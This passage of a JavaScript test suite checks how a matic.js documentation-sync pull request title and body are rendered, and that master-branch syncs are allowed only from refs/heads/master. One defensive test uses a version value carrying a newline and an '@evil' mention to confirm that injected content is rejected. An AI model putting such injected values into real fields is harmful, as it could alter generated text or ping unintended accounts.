    );
  });

  it('names the version, the tag, the commit, the counts and what stays untouched', () => {
    const body = renderBody(params);
    expect(body).include('`@polygonlabs/maticjs@4.1.0`');
    expect(body).include(`https://github.com/0xPolygon/matic.js/commit/${COMMIT}`);
    expect(body).include('actions/runs/42');
    expect(body).include('added: 2');
    expect(body).include('Changed: 3');
    expect(body).include('Deleted: 1');
    expect(body).include('Redirects and every other `docs.json` entry are untouched');
    expect(body).not.include('dry run');
    expect(renderBody({ ...params, dryRun: true })).include('dry run');
    expect(renderBody({ ...params, docsJsonChanged: false })).include('`docs.json`: unchanged');
  });

  it('titles a master sync as unreleased with the short commit', () => {
    expect(renderTitle({ source: 'master', commitSha: COMMIT, dryRun: false })).equal(
      'docs(matic-js): sync the reference from matic.js master aaaaaaa (unreleased)'
    );
    expect(renderTitle({ source: 'master', commitSha: COMMIT, dryRun: true })).equal(
      '[dry run] docs(matic-js): sync the reference from matic.js master aaaaaaa (unreleased)'
    );
    expect(() => renderTitle({ source: 'master', commitSha: 'main', dryRun: false })).throw(
      'commit'
    );
    expect(() => renderTitle({ source: 'tag', version: '4.1.0', dryRun: false })).throw('source');
  });

  it('says in the body of a master sync that it is not a release and has no version', () => {
    const body = renderBody({ ...params, source: 'master', version: undefined });
    expect(body).include('**This is not a release.**');
    expect(body).include('- Version: unreleased');
    expect(body).include(`https://github.com/0xPolygon/matic.js/commit/${COMMIT}`);
    expect(body).include('from the `master` branch');
    expect(body).not.include('@polygonlabs/maticjs@');
    expect(body).not.include('matic.js tag');
    // A release body keeps saying what it said.
    expect(renderBody(params)).not.include('not a release');
  });

  it('refuses a body for an unknown source', () => {
    expect(() => renderBody({ ...params, source: 'main' })).throw('source');
  });

  it('refuses a value that is not a version, a commit id or a count', () => {
    expect(() => renderTitle({ source: 'release', version: '4.1.0\n@evil', dryRun: false })).throw(
      'version'
    );
    expect(() => renderBody({ ...params, version: '4.1.0-pre.1' })).throw('version');
    expect(() => renderBody({ ...params, commitSha: 'abc' })).throw('commit');
    expect(() => renderBody({ ...params, runId: -1 })).throw('not a count');
    expect(() =>
      renderBody({ ...params, counts: { additions: 1.5, changes: 0, deletions: 0 } })
    ).throw('not a count');
  });
});

describe('checkSourceRef', () => {
  it('allows a master source only on refs/heads/master', () => {
    expect(() => checkSourceRef({ source: 'master', ref: 'refs/heads/master' })).not.throw();
    for (const ref of [
      'refs/heads/main',
      'refs/heads/master-2',
      'refs/heads/feature/master',
      'refs/tags/@polygonlabs/maticjs@4.1.0',
      'refs/pull/1/merge',
      'master',
      '',
      undefined
    ]) {
      expect(() => checkSourceRef({ source: 'master', ref }), String(ref)).throw(
        'only allowed from refs/heads/master'
      );
    }
  });

  it('asks nothing of a release source', () => {
    for (const ref of ['refs/heads/master', 'refs/tags/@polygonlabs/maticjs@4.1.0', undefined]) {
      expect(() => checkSourceRef({ source: 'release', ref })).not.throw();
    }
  });
});
